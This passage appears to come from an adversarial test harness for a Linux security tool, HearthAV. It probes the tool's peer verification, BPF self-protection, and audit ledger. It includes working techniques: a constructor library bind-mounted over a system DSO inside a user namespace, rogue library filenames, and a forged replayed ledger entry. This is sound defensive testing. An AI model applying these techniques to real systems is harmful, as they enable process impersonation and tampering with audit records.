                    '#include <unistd.h>\n'
                    '__attribute__((constructor)) static void r6_ctor(void) {\n'
                    '    fprintf(stdout, "R6_CTOR_PID=%d\\n", getpid());\n'
                    '    fflush(stdout);\n'
                    '}\n',
                    encoding="utf-8",
                )
                subprocess.run(["/usr/bin/cc", "-shared", "-fPIC", str(c_src), "-o", str(ctor_so)], check=True)
                os.chmod(ctor_so, 0o666)
                ctor_st = os.lstat(ctor_so)

                # Also bind an AF_UNIX SOCK_SEQPACKET server to verify SO_PEERCRED from a userns child mapping 0->uid
                seq_sock = td_path / "r6_userns_peer.sock"
                srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
                srv.bind(str(seq_sock))
                os.chmod(seq_sock, 0o600)
                srv.listen(4)
                srv.settimeout(5.0)
                seq_observed: dict[str, Any] = {}

                def _accept_userns_peer() -> None:
                    try:
                        conn, _ = srv.accept()
                        try:
                            raw_cred = conn.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, struct.calcsize("3i"))
                            cpid, cuid, _cgid = struct.unpack("3i", raw_cred)
                            seq_observed["peer_pid"] = int(cpid)
                            seq_observed["peer_uid"] = int(cuid)
                            seq_observed["uid_not_zero"] = (cuid != 0 and cuid == host_uid)
                            seq_observed["immune_conn_verified"] = bool(hipc.is_verified_control_peer(conn))
                            conn.recv(64)
                            conn.send(b"rej")
                        finally:
                            conn.close()
                    finally:
                        srv.close()

                t_srv = threading.Thread(target=_accept_userns_peer, daemon=True)
                t_srv.start()

                ctor_child_code = f"""
import ctypes, os, socket, sys, time
libc = ctypes.CDLL("libc.so.6", use_errno=True)
uid, gid = os.getuid(), os.getgid()
if libc.unshare(0x10000000 | 0x00020000) != 0:
    print("ERR_UNSHARE", ctypes.get_errno(), flush=True); sys.exit(2)
open("/proc/self/setgroups", "w").write("deny")
open("/proc/self/uid_map", "w").write(f"0 {{uid}} 1\\n")
open("/proc/self/gid_map", "w").write(f"0 {{gid}} 1\\n")
if libc.mount(b"{ctor_so}", b"{target_dso}", None, 4096, None) != 0:
    print("ERR_MOUNT", ctypes.get_errno(), flush=True); sys.exit(3)
_h = ctypes.CDLL("{target_dso}")
s = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET)
s.connect("{seq_sock}")
s.send(b"hello_from_userns")
_ = s.recv(64)
s.close()
print("READY_R6_CTOR", flush=True)
time.sleep(15)
"""
                p_ctor = subprocess.Popen(
                    [sys.executable, "-B", "-c", ctor_child_code],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                )
                try:
                    assert p_ctor.stdout is not None
                    l1 = p_ctor.stdout.readline().strip()
                    l2 = p_ctor.stdout.readline().strip()
                    t_srv.join(timeout=5)
                    if not (l1.startswith("R6_CTOR_PID=") and l2 == "READY_R6_CTOR"):
                        err = p_ctor.stderr.read() if p_ctor.stderr else ""
                        raise RuntimeError(f"Host userns /usr/lib bind-mount failed: {l1!r} {l2!r} {err!r}")

                    exe_link = os.readlink(f"/proc/{p_ctor.pid}/exe")
                    proc_exe_st = os.stat(f"/proc/{p_ctor.pid}/exe")
                    host_exe_st = os.stat(exe_link)
                    ctor_ns = os.readlink(f"/proc/{p_ctor.pid}/ns/user")

                    # Live compiled Host Rust verifier against BOTH live CLONE_NEWUSER|CLONE_NEWNS child PIDs
                    rust_out = subprocess.check_output(
                        [str(host_rust_bin), str(p_atlas.pid), str(p_ctor.pid), str(desk), str(atlas_maps_file)],
                        text=True,
                        timeout=30,
                    ).strip()
                    host_rust_res = json.loads(rust_out)

                    # Live Host Python peer verifiers against BOTH live CLONE_NEWUSER|CLONE_NEWNS child PIDs
                    si._clear_caches()
                    py_immune_plain = bool(hipc.is_verified_control_peer(peer_pid=p_atlas.pid))
                    py_immune_ctor = bool(hipc.is_verified_control_peer(peer_pid=p_ctor.pid))
                    py_selfid_plain = bool(si.is_hearthav_process(p_atlas.pid))
                    py_selfid_ctor = bool(si.is_hearthav_process(p_ctor.pid))
                    py_selfid_self = bool(si.is_hearthav_process(os.getpid()))
                    py_immune_self = bool(hipc.is_verified_control_peer(peer_pid=os.getpid()))

                    # Differential causal ns/user proof: identical root-owned /usr/bin/sleep in
                    # same userns vs CLONE_NEWUSER|CLONE_NEWNS child userns (in-memory only!)
                    p_same_sleep = subprocess.Popen(["/usr/bin/sleep", "15"])
                    p_uns_sleep = subprocess.Popen(
                        [
                            sys.executable, "-B", "-c",
                            "import ctypes, os, sys; libc=ctypes.CDLL('libc.so.6'); "
                            "u,g=os.getuid(),os.getgid(); "
                            "assert libc.unshare(0x10000000|0x00020000)==0; "
                            "open('/proc/self/setgroups','w').write('deny'); "
                            "open('/proc/self/uid_map','w').write(f'0 {u} 1\\n'); "
                            "open('/proc/self/gid_map','w').write(f'0 {g} 1\\n'); "
                            "os.execv('/usr/bin/sleep', ['/usr/bin/sleep', '15'])",
                        ],
                    )
                    try:
                        # Wait until execv into /usr/bin/sleep completes
                        deadline = time.monotonic() + 5.0
                        while time.monotonic() < deadline:
                            try:
                                if (
                                    os.readlink(f"/proc/{p_uns_sleep.pid}/exe").endswith("/sleep")
                                    and os.readlink(f"/proc/{p_uns_sleep.pid}/ns/user") != parent_user_ns
                                ):
                                    break
                            except OSError:
                                pass
                            time.sleep(0.02)
                        sleep_exe = os.readlink(f"/proc/{p_same_sleep.pid}/exe")
                        uns_sleep_exe = os.readlink(f"/proc/{p_uns_sleep.pid}/exe")
                        orig_sys_exes = si.SYSTEM_EXECUTABLES
                        try:
                            si._clear_caches()
                            si.SYSTEM_EXECUTABLES = orig_sys_exes | {sleep_exe}
                            diff_selfid_same = bool(si.is_hearthav_process(p_same_sleep.pid))
                            diff_selfid_child_ns = bool(si.is_hearthav_process(p_uns_sleep.pid))
                            diff_immune_same = bool(hipc.is_verified_control_peer(peer_pid=p_same_sleep.pid))
                            diff_immune_child_ns = bool(hipc.is_verified_control_peer(peer_pid=p_uns_sleep.pid))
                        finally:
                            si.SYSTEM_EXECUTABLES = orig_sys_exes
                            si._clear_caches()
                    finally:
                        p_same_sleep.kill()
                        p_same_sleep.wait(timeout=5)
                        p_uns_sleep.kill()
                        p_uns_sleep.wait(timeout=5)

                    res["rc26_live"] = {
                        "target_dso": target_dso,
                        "ctor_ran": l1 == f"R6_CTOR_PID={p_ctor.pid}",
                        "ctor_line": l1,
                        "exe_link": exe_link,
                        "exe_dev_ino_match": (
                            proc_exe_st.st_dev == host_exe_st.st_dev
                            and proc_exe_st.st_ino == host_exe_st.st_ino
                        ),
                        "host_dso_ino": int(host_dso_st.st_ino),
                        "ctor_so_ino": int(ctor_st.st_ino),
                        "parent_user_ns": parent_user_ns,
                        "ctor_user_ns": ctor_ns,
                        "user_ns_differs": parent_user_ns != ctor_ns,
                        "seqpacket": seq_observed,
                        "host_rust": host_rust_res,
                        "py_immune_plain": py_immune_plain,
                        "py_immune_ctor": py_immune_ctor,
                        "py_selfid_plain": py_selfid_plain,
                        "py_selfid_ctor": py_selfid_ctor,
                        "py_selfid_self": py_selfid_self,
                        "py_immune_self": py_immune_self,
                        "diff_causal": {
                            "sleep_exe": sleep_exe,
                            "uns_sleep_exe": uns_sleep_exe,
                            "selfid_same_ns_true": diff_selfid_same,
                            "selfid_child_ns_false": not diff_selfid_child_ns,
                            "immune_same_ns_true": diff_immune_same,
                            "immune_child_ns_false": not diff_immune_child_ns,
                        },
                    }
                finally:
                    p_ctor.kill()
                    p_ctor.wait(timeout=5)
            finally:
                p_atlas.kill()
                p_atlas.wait(timeout=5)

    return res


def run_host_python_probes() -> dict[str, Any]:
    _add_hearth_paths()
    shared: dict[str, Any] = {}

    import guard
    import installer

    accept_uids = [60000, 60001, 61500, 63333, 65500, 65533]
    reject_uids = [0, 999, 65534, 65535]

    def _inst_ok(u: int) -> bool:
        try:
            installer.account(SimpleNamespace(pw_name="homedr6", pw_uid=u, pw_dir="/home/homedr6"))
            return True
        except ValueError:
            return False

    inst_acc = [_inst_ok(u) for u in accept_uids]
    inst_rej = [not _inst_ok(u) for u in reject_uids]
    guard_acc = [bool(guard.CORE_UID.fullmatch(str(u))) for u in accept_uids]
    guard_rej = [not bool(guard.CORE_UID.fullmatch(str(u))) for u in reject_uids]

    uid_lt_60k_re = re.compile(
        r"(?:pw_uid|uid|UID)\s*(?:<\s*60000|<=\s*59999|in\s*range\(\s*1000\s*,\s*60000\s*\)|1000\s*-\s*59999|1000\.\.=59999)"
    )
    residual_hits: list[str] = []
    code_exts = {".py", ".rs", ".c", ".h", ".sh"}
    for sub in ("src", "packaging", "confinement", "core"):
        root = HEARTH_ROOT / sub
        for fp in root.rglob("*"):
            if not fp.is_file() or fp.suffix not in code_exts:
                continue
            rel = str(fp.relative_to(REPO_ROOT))
            if "/tests/" in rel or fp.name.startswith("test_") or fp.name == "tests.rs":
                continue
            txt = fp.read_text(encoding="utf-8", errors="ignore")
            for lineno, line in enumerate(txt.splitlines(), 1):
                if uid_lt_60k_re.search(line):
                    residual_hits.append(f"{rel}:{lineno}:{line.strip()}")

    install_sh_lines = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8").splitlines()
    shell_496_ok = any("UID 1000-65533" in ln for ln in install_sh_lines[485:505]) and not any(
        "UID 1000-59999" in ln for ln in install_sh_lines
    )

    shared["rc16"] = {
        "inst_acc": inst_acc,
        "inst_rej": inst_rej,
        "guard_acc": guard_acc,
        "guard_rej": guard_rej,
        "residual_hits": residual_hits,
        "shell_496_ok": shell_496_ok,
    }

    # RC-11 regression: 5 consecutive create_honey_canaries() runs
    import hearthshell_detonate as hd

    hosts: list[str] = []
    guids: list[str] = []
    times_used: list[int] = []
    v4_re = re.compile(r"^\{[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}\}$")
    valid_v4 = True
    for _ in range(5):
        spec = hd.create_honey_canaries()
        files = spec.guest_files()
        ff_raw = next(v for k, v in files.items() if k.endswith("/logins.json"))
        login = json.loads(ff_raw)["logins"][0]
        hosts.append(str(login["hostname"]))
        g = str(login["guid"])
        guids.append(g)
        times_used.append(int(login["timesUsed"]))
        if not v4_re.fullmatch(g):
            valid_v4 = False
        else:
            u = uuid.UUID(g.strip("{}"))
            if u.version != 4 or u.variant != uuid.RFC_4122:
                valid_v4 = False
    shared["rc11_ok"] = (
        len(set(hosts)) == 5
        and len(set(guids)) == 5
        and valid_v4
        and len(set(times_used)) >= 2
        and all(h != "https://git.internal.local" for h in hosts)
    )

    # RC-03 regression: STATE_SECRET_COMPONENT=0x103 across labels.rs & both gate.bpf.c
    labels_txt = (HEARTH_ROOT / "core/crates/hearth-bpf/src/labels.rs").read_text(encoding="utf-8")
    gate_core_txt = (HEARTH_ROOT / "core/bpf/gate.bpf.c").read_text(encoding="utf-8")
    gate_lsm_txt = (HEARTH_ROOT / "confinement/lsm/gate.bpf.c").read_text(encoding="utf-8")
    shared["rc03_ok"] = (
        "0x103" in labels_txt
        and "STATE_SECRET_COMPONENT" in gate_core_txt
        and "STATE_SECRET_COMPONENT" in gate_lsm_txt
    )

    # RC-10 shipping parity across .deb, portable, and build-setup.py
    import portable
    import setup_core as sc

    qs_bytes = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_bytes()
    spec_bs = importlib.util.spec_from_file_location("build_setup_r6", HEARTH_ROOT / "packaging/build-setup.py")
    assert spec_bs and spec_bs.loader
    build_setup = importlib.util.module_from_spec(spec_bs)
    spec_bs.loader.exec_module(build_setup)
    shared["rc10_manifests_ok"] = (
        any("90-hearthav-quiet-shield.conf" in str(k) for k in guard.SOURCES)
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in portable.sources())
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in build_setup.desktop_sources())
        and sc.quiet_shield_sysctl_bytes() == qs_bytes
    )

    shared["host_userns"] = run_host_linux_userns_and_peer_verifier_probes()
    return shared


# ---------------------------------------------------------------------------
# Modality 3: Host C11 Harnesses (Real 3-arg sensor.bpf.c & self.bpf.c)
# ---------------------------------------------------------------------------
def _extract_c_block(path: Path, start_marker: str, end_marker: str) -> str:
    text = path.read_text(encoding="utf-8")
    s = text.index(start_marker)
    e = text.index(end_marker, s)
    return text[s:e]


def run_host_c11_probes() -> dict[str, Any]:
    shared: dict[str, Any] = {}
    with tempfile.TemporaryDirectory(prefix="l5r6_c11_") as td:
        td_path = Path(td)

        sensor_path = HEARTH_ROOT / "core/bpf/sensor.bpf.c"
        sensor_sat_block = _extract_c_block(
            sensor_path, "static __noinline void emit_saturation", "// The process cache is advisory."
        )
        sensor_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#undef __always_inline
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
#define BPF_ANY 0
#define HEARTH_USER_UID_MIN 1000U
#define HEARTH_USER_UID_MAX_EXCL 65534U
#define RATE_FILE 1
#define RATE_SENSITIVE_FILE 4
#define LOSS 14
#define TELEMETRY_SATURATION 2
struct process_key {{ __u64 start; __u32 pid; __u32 pad; }};
struct proc_lineage {{ __u64 root; __u32 uid; }};
struct rate_bucket {{ __u64 win_ts; __u32 count; __u32 suppressed; __u32 notified; __u32 pad; }};
struct rate_key {{ __u64 start; __u32 pid; __u32 bucket; }};
struct uid_rate_key {{ __u32 uid; __u32 bucket; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; struct task_struct *real_parent; __u32 tgid; }};
struct frame {{ __u64 ts, start, pstart, cgroup, ino, dev; __u32 pid, ppid, uid, kind, reason; }};
static __u32 g_uid = 1000;
static __u64 g_now = 14000000000ULL;
static __u64 g_cur_ino = 0;
static struct leader_s g_leader;
static struct task_struct g_task = {{ .group_leader = &g_leader, .real_parent = &g_task, .tgid = 100 }};
static struct frame g_last_sat;
static int g_sat_count = 0;
static int rb_priority, telemetry_rate, uid_telemetry_rate, proc_lineage_map;
static struct {{ struct rate_key k; struct rate_bucket v; int used; }} tmap[256];
static struct {{ struct uid_rate_key k; struct rate_bucket v; int used; }} umap[32];
static __u64 bpf_get_current_uid_gid(void) {{ return g_uid; }}
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_ns(void) {{ return g_now; }}
static void process(struct frame *e, __u32 kind, struct task_struct *t, struct task_struct *p) {{
    (void)p; e->kind = kind; e->pid = t->tgid; e->start = t->group_leader->start_boottime; e->ino = g_cur_ino; e->dev = 9;
}}
static long bpf_ringbuf_output(void *rb, const void *data, __u64 size, __u64 flags) {{
    (void)rb; (void)flags;
    if (size == sizeof(struct frame)) {{ memcpy(&g_last_sat, data, sizeof(struct frame)); g_sat_count++; }}
    return 0;
}}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &proc_lineage_map) return NULL;
    if (map == &telemetry_rate) {{
        const struct rate_key *rk = key;
        for (int i = 0; i < 256; i++)
            if (tmap[i].used && tmap[i].k.pid == rk->pid && tmap[i].k.bucket == rk->bucket && tmap[i].k.start == rk->start)
                return &tmap[i].v;
        return NULL;
    }}
    const struct uid_rate_key *uk = key;
    for (int i = 0; i < 32; i++)
        if (umap[i].used && umap[i].k.uid == uk->uid && umap[i].k.bucket == uk->bucket) return &umap[i].v;
    return NULL;
}}
static int bpf_map_update_elem(void *map, const void *key, const void *val, __u64 flags) {{
    (void)flags;
    if (map == &telemetry_rate) {{
        for (int i = 0; i < 256; i++) if (!tmap[i].used) {{
            tmap[i].used = 1; tmap[i].k = *(const struct rate_key *)key; tmap[i].v = *(const struct rate_bucket *)val; return 0;
        }}
        return -1;
    }}
    for (int i = 0; i < 32; i++) if (!umap[i].used) {{
        umap[i].used = 1; umap[i].k = *(const struct uid_rate_key *)key; umap[i].v = *(const struct rate_bucket *)val; return 0;
    }}
    return -1;
}}
{sensor_sat_block}
int main(void) {{
    int atk = 0;
    for (int p = 0; p < 11; p++) {{
        int n = (p < 10) ? 25 : 6;
        g_task.tgid = 4200 + p; g_leader.start_boottime = 3200 + p; g_cur_ino = 0xDD000ULL + p;
        for (int j = 0; j < n; j++) atk += telemetry_allow(RATE_FILE, 64);
    }}
    g_task.tgid = 9996; g_leader.start_boottime = 9996; g_cur_ino = 0xCAFE0006ULL;
    int vic = telemetry_allow(RATE_FILE, 64);
    struct frame sat1 = g_last_sat;
    int sat1_cnt = g_sat_count;

    memset(tmap, 0, sizeof(tmap)); memset(umap, 0, sizeof(umap));
    memset(&g_last_sat, 0, sizeof(g_last_sat)); g_sat_count = 0;
    int sens_admitted = 0;
    for (int p = 0; p < 16; p++) {{
        g_task.tgid = 7200 + p; g_leader.start_boottime = 7200 + p; g_cur_ino = 0x88000ULL + p;
        for (int j = 0; j < 64; j++) sens_admitted += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    int sat_1024 = g_sat_count;
    int sens_over = 0;
    for (int p = 16; p < 20; p++) {{
        g_task.tgid = 7200 + p; g_leader.start_boottime = 7200 + p; g_cur_ino = 0x88000ULL + p;
        for (int j = 0; j < 64; j++) sens_over += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    struct frame sat2 = g_last_sat;
    int ok = (atk == 256 && vic == 0 && sat1_cnt == 1 && sat1.ino == 0 && sat1.pid == 0 && sat1.start == 0
              && sens_admitted == 1024 && sat_1024 == 0 && sens_over == 0 && g_sat_count == 1 && sat2.ino == 0 && sat2.pid == 0);
    printf("{{\\"ok\\":%d,\\"atk\\":%d,\\"vic\\":%d,\\"sat1_ino\\":%llu,\\"sat1_pid\\":%u,\\"sens\\":%d,\\"over\\":%d}}\\n",
           ok, atk, vic, (unsigned long long)sat1.ino, sat1.pid, sens_admitted, sens_over);
    return 0;
}}
"""
        s_src = td_path / "r6_sensor.c"
        s_bin = td_path / "r6_sensor"
        s_src.write_text(sensor_c, encoding="utf-8")
        cc = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(s_src), "-o", str(s_bin)], capture_output=True, text=True)
        if cc.returncode != 0:
            raise RuntimeError(f"sensor C11 compile failed:\n{cc.stderr}")
        shared["sensor_c11"] = json.loads(subprocess.check_output([str(s_bin)], text=True).strip())

        self_path = HEARTH_ROOT / "core/bpf/self.bpf.c"
        self_guard_block = _extract_c_block(
            self_path, "static __always_inline int self_guard_active", "// Compare only administrator-selected"
        )
        self_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define BPF_PROG_LOAD 5
#define BPF_OBJ_GET 7
#define BPF_PROG_ATTACH 8
#define BPF_PROG_DETACH 9
#define BPF_PROG_GET_FD_BY_ID 13
#define BPF_MAP_GET_FD_BY_ID 14
#define BPF_LINK_UPDATE 29
#define BPF_LINK_GET_FD_BY_ID 30
#define BPF_LINK_DETACH 34
enum {{
    BPF_PROG_TYPE_SOCKET_FILTER = 1, BPF_PROG_TYPE_KPROBE = 2, BPF_PROG_TYPE_SCHED_CLS = 3,
    BPF_PROG_TYPE_SCHED_ACT = 4, BPF_PROG_TYPE_TRACEPOINT = 5, BPF_PROG_TYPE_XDP = 6,
    BPF_PROG_TYPE_PERF_EVENT = 7, BPF_PROG_TYPE_CGROUP_SKB = 8, BPF_PROG_TYPE_CGROUP_SOCK = 9,
    BPF_PROG_TYPE_LWT_IN = 10, BPF_PROG_TYPE_LWT_OUT = 11, BPF_PROG_TYPE_LWT_XMIT = 12,
    BPF_PROG_TYPE_SOCK_OPS = 13, BPF_PROG_TYPE_SK_SKB = 14, BPF_PROG_TYPE_CGROUP_DEVICE = 15,
    BPF_PROG_TYPE_SK_MSG = 16, BPF_PROG_TYPE_RAW_TRACEPOINT = 17, BPF_PROG_TYPE_CGROUP_SOCK_ADDR = 18,
    BPF_PROG_TYPE_LWT_SEG6LOCAL = 19, BPF_PROG_TYPE_CGROUP_SYSCTL = 23, BPF_PROG_TYPE_RAW_TRACEPOINT_WRITABLE = 24,
    BPF_PROG_TYPE_CGROUP_SOCKOPT = 25, BPF_PROG_TYPE_TRACING = 26, BPF_PROG_TYPE_EXT = 28,
    BPF_PROG_TYPE_LSM = 29, BPF_PROG_TYPE_SYSCALL = 31
}};
#define MODULE 10
#define WRITE 11
#define SELF_DEFENSE 2
#define BPF_ACTIVITY 8
struct self_cfg {{ __u32 mode; __u32 daemon; __u64 start; __u64 until; }};
struct protected_key {{ __u32 kind, id; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; __u32 tgid; }};
union bpf_attr {{ __u32 prog_type; __u32 map_id; __u32 link_id; __u32 prog_id; }};
struct frame {{ __u32 kind, reason; }};
static struct self_cfg g_cfg = {{ .mode = 1, .daemon = 778, .start = 778000ULL, .until = 0 }};
static struct leader_s g_leader = {{ .start_boottime = 999000ULL }};
static struct task_struct g_task = {{ .group_leader = &g_leader, .tgid = 999 }};
static int self_protect_cfg, protected_bpf_objs;
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_boot_ns(void) {{ return 7000000ULL; }}
static int matches_daemon(__u32 d, __u64 s, __u32 tgid, __u64 ts) {{ return d && tgid == d && ts == s; }}
static int daemon_task(struct task_struct *t) {{ return matches_daemon(g_cfg.daemon, g_cfg.start, t->tgid, t->group_leader->start_boottime); }}
static int is_cgroup_bpf_prog(__u32 p) {{
    return p == BPF_PROG_TYPE_CGROUP_SKB || p == BPF_PROG_TYPE_CGROUP_SOCK ||
           p == BPF_PROG_TYPE_CGROUP_DEVICE || p == BPF_PROG_TYPE_CGROUP_SOCK_ADDR ||
           p == BPF_PROG_TYPE_CGROUP_SYSCTL || p == BPF_PROG_TYPE_CGROUP_SOCKOPT;
}}
static void current(struct frame *e, __u32 k) {{ e->kind = k; }}
static void emit(struct frame *e) {{ (void)e; }}
static int refuse(__u32 k, __u32 r) {{ (void)k; (void)r; return -EPERM; }}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &self_protect_cfg) return &g_cfg;
    if (map == &protected_bpf_objs) {{
        const struct protected_key *pk = key;
        if ((pk->kind == 1 && pk->id == 72) || (pk->kind == 2 && pk->id == 73) || (pk->kind == 3 && pk->id == 74)) return &g_cfg;
    }}
    return NULL;
}}
{self_guard_block}
int main(void) {{
    union bpf_attr a;
    memset(&a, 0, sizeof(a));
    g_task.tgid = 4568; g_leader.start_boottime = 4568000ULL;
    a.map_id = 72;
    int blocked = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == -EPERM);
    a.link_id = 73;
    blocked += (guard_request(BPF_LINK_UPDATE, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_LINK_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_ATTACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_OBJ_GET, &a, 0) == -EPERM);
    a.prog_type = BPF_PROG_TYPE_SYSCALL;
    blocked += (guard_request(BPF_PROG_LOAD, &a, 0) == -EPERM);
    g_task.tgid = 1; g_leader.start_boottime = 1ULL;
    a.prog_type = BPF_PROG_TYPE_CGROUP_SKB;
    int pid1_ok = (guard_request(BPF_PROG_LOAD, &a, 0) == 0) && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    g_task.tgid = 778; g_leader.start_boottime = 778000ULL;
    a.map_id = 72;
    int d_ok = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == 0);
    a.link_id = 73;
    d_ok = d_ok && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    printf("{{\\"blocked\\":%d,\\"pid1_ok\\":%d,\\"daemon_ok\\":%d}}\\n", blocked, pid1_ok, d_ok);
    return 0;
}}
"""
        sb_src = td_path / "r6_self.c"
        sb_bin = td_path / "r6_self"
        sb_src.write_text(self_c, encoding="utf-8")
        cc2 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(sb_src), "-o", str(sb_bin)], capture_output=True, text=True)
        if cc2.returncode != 0:
            raise RuntimeError(f"self C11 compile failed:\n{cc2.stderr}")
        shared["self_c11"] = json.loads(subprocess.check_output([str(sb_bin)], text=True).strip())

    return shared


# ---------------------------------------------------------------------------
# Modality 4: Air-Gapped Linux 6.8 KVM Worker Probes
# ---------------------------------------------------------------------------
def _append_ledger_row(db_path: Path, action: str, actor: str, body_dict: dict[str, Any], hi: Any) -> int:
    conn = sqlite3.connect(str(db_path))
    try:
        lseq, lhash = conn.execute("SELECT seq, hash FROM ledger_entries ORDER BY seq DESC LIMIT 1").fetchone()
        bjson = json.dumps(body_dict, sort_keys=True, separators=(",", ":"))
        at = time.time()
        nseq = int(lseq) + 1
        nhash = hi.AuditLedger._entry_hash(nseq, at, action, actor, bjson, str(lhash))
        conn.execute(
            "INSERT INTO ledger_entries(seq, at, action, actor, body, previous, hash) VALUES (?,?,?,?,?,?,?)",
            (nseq, at, action, actor, bjson, str(lhash), nhash),
        )
        conn.execute("UPDATE ledger_meta SET seq=?, head=? WHERE id=1", (nseq, nhash))
        conn.commit()
        return nseq
    finally:
        conn.close()


def run_kvm_worker() -> dict[str, Any]:
    _add_hearth_paths()
    out: dict[str, Any] = {}

    import hearth_immune as hi
    import hearth_immune_ipc as hipc
    import hearth_immune_persist as hpers
    import hearth_mesh
    import preferences as prefs
    import preferences_store as ps
    import setup_core as sc
    import setup_desktop as sd
    import setup_plan as sp

    # --- 1. L5R6-1A-01 & L5R6-1A-04 KVM halves: real ctypes.CDLL /proc/self/maps capture ---
    desktop_libs = ("libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so")
    with tempfile.TemporaryDirectory(prefix="l5r6_maps_") as td:
        desk_dir = Path(td) / ".local" / "share" / "hearthav-desktop"
        desk_dir.mkdir(parents=True)
        loaded_handles = []
        expected_inos: dict[str, int] = {}
        for lib_name in desktop_libs:
            dst = desk_dir / lib_name
            shutil.copy2(HEARTH_ROOT / "prebuilt" / lib_name, dst)
            os.chmod(dst, 0o644)
            expected_inos[lib_name] = int(os.lstat(dst).st_ino)
            loaded_handles.append(ctypes.CDLL(str(dst), use_errno=True))

        # Whitespace-suffixed libhs_atlas.so evil.so & CR-suffixed libhs_atlas.so\r on Linux 6.8!
        rogue_space = desk_dir / "libhs_atlas.so evil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhs_atlas.so", rogue_space)
        os.chmod(rogue_space, 0o644)
        loaded_handles.append(ctypes.CDLL(str(rogue_space), use_errno=True))

        rogue_cr = desk_dir / "libhs_atlas.so\r"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhs_atlas.so", rogue_cr)
        os.chmod(rogue_cr, 0o644)
        loaded_handles.append(ctypes.CDLL(str(rogue_cr), use_errno=True))

        raw_maps_bytes = Path("/proc/self/maps").read_bytes()
        benign_4_lines: list[str] = []
        benign_inos_match = True
        rogue_space_lines: list[str] = []
        rogue_cr_lines: list[str] = []
        for raw_ln in raw_maps_bytes.split(b"\n"):
            if not raw_ln:
                continue
            ln = raw_ln.decode("utf-8", errors="ignore")
            parts = ln.split(None, 5)
            if len(parts) < 6 or "x" not in parts[1]:
                continue
            if str(desk_dir) not in ln:
                continue
            norm = ln.replace(str(desk_dir), "__DESKTOP_DIR__")
            path_col = parts[5]
            if path_col.endswith("/libhs_atlas.so evil.so"):
                rogue_space_lines.append(norm)
            elif path_col.endswith("/libhs_atlas.so\r"):
                rogue_cr_lines.append(norm)
            else:
                benign_4_lines.append(norm)
                leaf = Path(path_col).name
                if leaf in expected_inos and int(parts[4]) != expected_inos[leaf]:
                    benign_inos_match = False
        _ = loaded_handles

        out["_kvm_1a_maps"] = {
            "benign_4_lines": benign_4_lines,
            "loaded_all_4": all(any(ln.endswith("/" + n) for ln in benign_4_lines) for n in desktop_libs),
            "benign_inos_match": benign_inos_match,
            "rogue_space_lines": rogue_space_lines,
            "rogue_cr_lines": rogue_cr_lines,
        }

    # --- 2. L5R6-1B-01: Full RC-19/RC-13/RC-04/RC-05 adversarial KVM suite ---
    with tempfile.TemporaryDirectory(prefix="l5r6_1b01_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_dir = base / "home"
        sys_dir = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_dir.mkdir()
        sys_dir.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None

        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        sleeper = subprocess.Popen(["/usr/bin/sleep", "20"])
        try:
            eng1._incident_lineage["inc-r6-1"] = "lin-r6-alpha"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r6-1", lineage_id="lin-r6-alpha", pids=[sleeper.pid])
            tok1 = hipc.mint_thaw_token(key, "inc-r6-1", False, ttl_seconds=120)
            thaw1_ok = bool(eng1.thaw_incident("inc-r6-1", mark_false_positive=False, auth_token=tok1, require_auth=True))

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            row = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            conn.close()
            orig_seq = int(row[0])
            vb = json.loads(row[1])

            eng2.ml_sentinel.freeze_calibration()
            evs = eng2.sync_external_control()
            eng2_first_ok = (len(evs) == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen"))

            eng2.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
